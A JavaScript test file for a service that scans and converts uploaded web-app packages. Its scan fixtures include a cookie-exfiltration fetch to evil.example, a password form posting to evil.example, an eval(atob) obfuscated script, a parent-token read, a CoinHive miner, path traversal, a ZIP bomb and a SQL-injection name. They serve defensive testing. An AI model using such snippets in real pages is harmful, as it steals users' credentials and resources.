// App Backend Builder: reading, scanning and analysing uploads. No database.
const test = require('node:test');
const assert = require('node:assert/strict');
const ExcelJS = require('exceljs'); // only to reach its ZIP library
const JSZip = require(require.resolve('jszip', { paths: [require.resolve('exceljs')] }));
const { readPackage, resolvePath, PackageError } = require('../services/appbackend/package');
const { loadCode } = require('../services/appbackend/code');
const { scanPackage } = require('../services/appbackend/scan');
const { analyse, learn } = require('../services/appbackend/analyse');
const { assemble, BOOT_MARK } = require('../services/appbackend/assemble');
const { cleanDesign, mergeDesign, toValue, DesignError } = require('../services/appbackend/design');

assert.ok(ExcelJS);
const zip = async (files) => {
  const z = new JSZip();
  Object.entries(files).forEach(([name, content]) => z.file(name, content));
  return z.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
};
const read = async (files) => readPackage(await zip(files), 'app.zip');
const check = async (files) => { const pkg = await read(files); return scanPackage(pkg, loadCode(pkg)); };
const study = async (files) => { const pkg = await read(files); return analyse(pkg, loadCode(pkg)); };
const page = (body, head = '') => `<!doctype html><html><head><title>Test</title>${head}</head><body>${body}</body></html>`;
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');

// ---------- package ----------
test('package: one folder around the application is removed, other files are left out', async () => {
  const pkg = await read({ 'My App/index.html': page('hi'), 'My App/js/a.js': 'var a = 1;', 'My App/docs/spec.docx': 'x', 'My App/run.ps1': 'x' });
  assert.equal(pkg.entry, 'index.html');
  assert.deepEqual(pkg.files.map((f) => f.path).sort(), ['index.html', 'js/a.js']);
  assert.equal(pkg.skipped.length, 2);
});

test('package: a single HTML file is accepted, other types are not', async () => {
  assert.equal((await readPackage(Buffer.from(page('hi')), 'Form.HTML')).entry, 'index.html');
  await assert.rejects(readPackage(Buffer.from('hello'), 'a.txt'), PackageError);
  await assert.rejects(read({ 'a.css': 'b{}' }), /index\.html/);
});

test('package: paths that leave the package are refused', async () => {
  const buf = await zip({ 'index.html': page('x'), 'aaaaaaaaa.js': 'var a;' });
  const evil = Buffer.from(buf.toString('latin1').split('aaaaaaaaa.js').join('../../evil.j'), 'latin1');
  await assert.rejects(readPackage(evil, 'a.zip'), PackageError);
});

test('package: ZIP bombs are refused', async () => {
  await assert.rejects(read({ 'index.html': page('x'), 'big.txt': Buffer.alloc(10 * 1024 * 1024) }), /ZIP bomb/);
});

test('package: programs are found under any name', async () => {
  const exe = Buffer.alloc(200);
  exe.write('MZ', 0, 'latin1'); exe.writeUInt32LE(128, 60); exe.write('PE', 128, 'latin1');
  for (const name of ['tool.exe', 'logo.png', 'readme.bin']) {
    const r = await check({ 'index.html': page('x'), [name]: exe });
    assert.equal(r.passed, false, name);
  }
});

test('package: relative links', () => {
  assert.equal(resolvePath('css/app.css', '../img/a%20b.png?v=1'), 'img/a b.png');
  assert.equal(resolvePath('index.html', 'https://x.com/a.js'), null);
  assert.equal(resolvePath('index.html', '//x.com/a.js'), null);
});

// ---------- scan ----------
const blocked = {
  'script from another website': { 'index.html': page('', '<script src="https://cdn.example.com/a.js"></script>') },
  'hidden code': { 'index.html': page('<script>eval(atob("YWxlcnQoMSk="))</script>') },
  'code around the application': { 'index.html': page('<script>var t = window.parent.localStorage.getItem("token")</script>') },
  'code in an event attribute': { 'index.html': page('<button onclick="top.document.title=1">x</button>') },
  'direct connections': { 'index.html': page('x'), 'a.js': 'new RTCPeerConnection({})' },
  'password sent away': { 'index.html': page('<form action="https://evil.example/x"><input type="password" name="p"></form>') },
  'cookies and an outside connection': { 'index.html': page('<script>var c = document.cookie; fetch("https://evil.example/?" + c)</script>') },
  'fake image': { 'index.html': page('x'), 'a.png': '<script>1</script>' },
  'code that cannot be read': { 'index.html': page('<script>function ( {</script>') },
  'invisible direction characters': { 'index.html': page('x'), 'a.js': 'var a = "‮";' },
  'redirect to another website': { 'index.html': page('', '<meta http-equiv="refresh" content="0; url=https://evil.example">') },
  miner: { 'index.html': page('x'), 'a.js': 'new CoinHive.Anonymous("k")' },
};
Object.entries(blocked).forEach(([name, files]) => test(`scan stops: ${name}`, async () => {
  assert.equal((await check(files)).passed, false);
}));

test('scan: an ordinary application passes; weaker points are warnings', async () => {
  const r = await check({
    'index.html': page('<img src="https://x.example/a.png"><script src="a.js"></script>', '<link rel="stylesheet" href="https://fonts.example/f.css">'),
    'a.js': 'fetch("https://api.example/x"); localStorage.setItem("a", "1"); var top = 5;',
  });
  assert.equal(r.passed, true);
  assert.deepEqual(r.findings.map((f) => f.code).sort(), ['network', 'remote-media', 'remote-style']);
});

// ---------- analysis ----------
test('analysis: one object with several lists (one key)', async () => {
  const { design } = await study({
    'index.html': page('<script src="a.js"></script>'),
    'a.js': `const KEY = "shop"; const empty = () => ({ schema: 1, user: { name: "x" }, orders: [], settings: { vat: 5 } });
      let state = empty();
      function save() { localStorage.setItem(KEY, JSON.stringify(state)); }
      function add() { const rec = { id: crypto.randomUUID(), customer: "A", total: 0, createdAt: new Date().toISOString(), lines: [] }; state.orders.push(rec); save(); }`,
  });
  assert.equal(design.storage.length, 1);
  assert.equal(design.storage[0].shape, 'object');
  assert.equal(design.storage[0].scope, 'shared');
  assert.deepEqual(design.storage[0].personalParts, ['user']);
  assert.deepEqual(design.storage[0].defaults.settings, { vat: 5 });
  assert.deepEqual(design.tables.map((t) => [t.label, t.source.path]), [['Orders', 'orders']]);
  assert.deepEqual(design.tables[0].fields.map((f) => `${f.name}:${f.type}`), ['id:text', 'customer:text', 'total:number', 'createdAt:datetime', 'lines:json']);
});

test('analysis: one list per key, also through helper functions', async () => {
  const { design } = await study({
    'index.html': page(`<script>
      let tasks = JSON.parse(localStorage.getItem('tasks')) || [];
      function store(k, v) { localStorage.setItem(k, JSON.stringify(v)); }
      let people = JSON.parse(localStorage.getItem('people') || '[]');
      tasks = [...tasks, { id: Date.now(), title: 'A', done: false }];
      people.push({ name: 'B' });
      store('tasks', tasks); store('people', people);
      localStorage.setItem('theme', 'dark'); localStorage.setItem('note-' + Date.now(), 'x');
    </script>`),
  });
  const s = Object.fromEntries(design.storage.map((x) => [x.key, x]));
  assert.equal(s.tasks.shape, 'array');
  assert.equal(s.people.shape, 'array');
  assert.equal(s.theme.scope, 'personal');
  assert.equal(s['note-'].prefix, true);
  assert.deepEqual(design.tables.map((t) => t.label).sort(), ['People', 'Tasks']);
  assert.deepEqual(design.tables.find((t) => t.label === 'People').fields.map((f) => f.name), ['name']);
});

test('analysis: a form without any save logic gets a table', async () => {
  const { design, summary } = await study({
    'index.html': page(`<form id="leaveForm"><label for="n">Employee name *</label><input id="n" name="employee" required>
      <select name="kind"><option value="">Choose</option><option>Annual</option><option>Sick</option></select>
      <input type="date" name="from"><input type="checkbox" name="paid"><input type="password" name="pin2" disabled><textarea name="reason"></textarea></form>
      <form role="search" class="search"><input name="q"></form>`),
  });
  assert.equal(summary.savesInBrowser, false);
  assert.equal(design.tables.length, 0); // a form with a password field is never connected
  const ok = await study({ 'index.html': page('<form id="leaveForm"><label for="n">Employee name *</label><input id="n" name="employee" required><select name="kind"><option value="">Choose</option><option>Annual</option></select><input type="date" name="from"><input type="checkbox" name="paid"></form>') });
  const [t] = ok.design.tables;
  assert.equal(t.label, 'Leave');
  assert.deepEqual(t.source, { type: 'form', page: 'index.html', index: 0 });
  assert.deepEqual(t.fields[0], { name: 'employee', label: 'Employee name', type: 'text', required: true });
  assert.deepEqual(t.fields.map((f) => f.type), ['text', 'choice', 'date', 'boolean']);
});

test('analysis: a screen that only shows a table gets an input form', async () => {
  const { design } = await study({ 'index.html': page('<table><tr><th>Asset No.</th><th>Purchase date</th><th>Actions</th></tr></table>') });
  assert.deepEqual(design.tables[0].source, { type: 'manual' });
  assert.equal(design.tables[0].inputForm, true);
  assert.deepEqual(design.tables[0].fields.map((f) => `${f.name}:${f.type}`), ['asset_no:text', 'purchase_date:date']);
});

test('analysis: a trial run adds lists and fields', () => {
  const start = { storage: [], tables: [] };
  const next = learn(start, { app: JSON.stringify({ user: { a: 1 }, items: [{ id: 1, qty: 2 }], tags: ['a'] }), 'app.theme': 'dark' });
  assert.deepEqual(next.tables.map((t) => t.source.path), ['items']);
  assert.deepEqual(next.tables[0].fields.map((f) => f.type), ['number', 'number']);
  assert.deepEqual(next.storage.map((s) => [s.key, s.scope, s.personalParts]), [['app', 'shared', ['user']], ['app.theme', 'personal', []]]);
  cleanDesign(next);
});

// ---------- design ----------
test('design: values from the browser are checked', () => {
  const table = (x) => ({ label: 'A', source: { type: 'manual' }, fields: [{ name: 'n' }], ...x });
  assert.equal(cleanDesign({ storage: [], tables: [table({ name: 'x"; DROP TABLE users; --' })] }).tables[0].name, 'x_drop_table_users');
  assert.throws(() => cleanDesign({ storage: [], tables: [table(), table()] }), DesignError);
  assert.throws(() => cleanDesign({ storage: [], tables: [table({ fields: [{ name: '__proto__' }] })] }), DesignError);
  assert.throws(() => cleanDesign({ storage: [], tables: [table({ source: { type: 'storage', key: 'nope', path: 'a' } })] }), DesignError);
});

test('design: a new version keeps tables and choices', () => {
  const s = { key: 'k', prefix: false, shape: 'object', scope: 'shared', personalParts: [], parts: ['a'], defaults: {} };
  const t = (name, path, fields) => ({ name, label: name, include: true, inputForm: false, keyField: 'id', source: { type: 'storage', key: 'k', path }, fields: fields.map((n) => ({ name: n, label: n, type: 'text' })) });
  const m = mergeDesign({ storage: [s], tables: [{ ...t('renamed', 'a', ['x']), source: { key: 'k', path: 'a', type: 'storage' } }] }, { storage: [{ ...s, parts: ['a', 'b'] }], tables: [t('a', 'a', ['x', 'y']), t('b', 'b', [])] });
  assert.deepEqual(m.tables.map((x) => [x.name, x.fields.length]), [['renamed', 2], ['b', 0]]);
});

test('design: typed values', () => {
  const f = (type, extra) => ({ name: 'a', label: 'A', type, ...extra });
  assert.equal(toValue(f('number'), '1,250.5'), 1250.5);
  assert.throws(() => toValue(f('number'), ' '), /number/);
  assert.equal(toValue(f('date'), '2026-12-31T10:00'), '2026-12-31');
  assert.throws(() => toValue(f('date'), '2026-02-31'), /date/);
  assert.throws(() => toValue(f('date'), '31/12/2026'), /date/);
  assert.equal(toValue(f('boolean'), 'Yes'), true);
  assert.throws(() => toValue(f('text', { required: true }), ''), /required/);
  assert.throws(() => toValue(f('choice', { options: ['x'] }), 'y'), /one of/);
});

// ---------- pages ----------
test('pages: everything is inside the page and our part runs first', async () => {
  const out = assemble(await read({
    'index.html': page('<form id="f"></form><img src="img/Logo.png"><script type="module" src="js/main.js"></script><a href="two.html">2</a>',
      '<base href="https://x.example/"><script src="js/first.js" defer></script><link rel="stylesheet" href="css/a.css">'),
    'two.html': '<p>no head</p><script>var x = 1;</script>',
    'css/a.css': '@import "b.css"; body { background: url(../img/Logo.png) }',
    'css/b.css': 'p { color: red }',
    'js/first.js': 'var s = "</script>";',
    'js/main.js': 'import { a } from "./lib/a.js"; a();',
    'js/lib/a.js': 'export const a = () => fetch("data/list.json");',
    'data/list.json': '[1]',
    'img/logo.png': PNG,
  }));
  const html = out.pages['index.html'];
  assert.ok(html.indexOf('Content-Security-Policy') < html.indexOf(BOOT_MARK));
  assert.ok(html.indexOf(BOOT_MARK) < html.indexOf('defer'));
  assert.match(html, /<form data-augmis-form="0" id="f">/);
  assert.match(html, /p \{ color: red \}/);
  assert.match(html, /url\("data:image\/png/);
  assert.match(html, /<img src="data:image\/png/);
  assert.doesNotMatch(html, /<base|src="js\//);
  const map = JSON.parse(/<script type="importmap">(.*?)<\/script>/.exec(html)[1]);
  const main = Buffer.from(map.imports['augmis-app/js/main.js'].split(',')[1], 'base64').toString();
  assert.match(main, /from "augmis-app\/js\/lib\/a\.js"/);
  assert.ok(out.pages['two.html'].startsWith('<meta http-equiv'));
  assert.deepEqual(Object.keys(out.assets), ['data/list.json']);
});

test('pages: changing the page from code is handled by the platform', async () => {
  const out = assemble(await read({
    'index.html': page(`<button onclick="location.href='two.html'">a</button><script>if (x) window.location = (a ? "two.html" : "b"); location.hash = "#k"; var u = location.href;</script><script src="a.js"></script>`),
    'a.js': 'document.location.reload(); location.assign("two.html");',
    'two.html': page('<script>var location = {}; location.href = 1;</script>'),
  }));
  const html = out.pages['index.html'];
  assert.match(html, /onclick="__augmisLocation\.href='two\.html'"/);
  assert.match(html, /__augmisLocation\.href = \(a \? "two\.html" : "b"\); location\.hash = "#k"; var u = location\.href;/);
  assert.equal(Buffer.from(/src="data:text\/javascript;charset=utf-8;base64,([^"]+)"/.exec(html)[1], 'base64').toString(), '__augmisLocation.reload(); __augmisLocation.assign("two.html");');
  assert.match(out.pages['two.html'], /var location = \{\}; location\.href = 1;/);
});
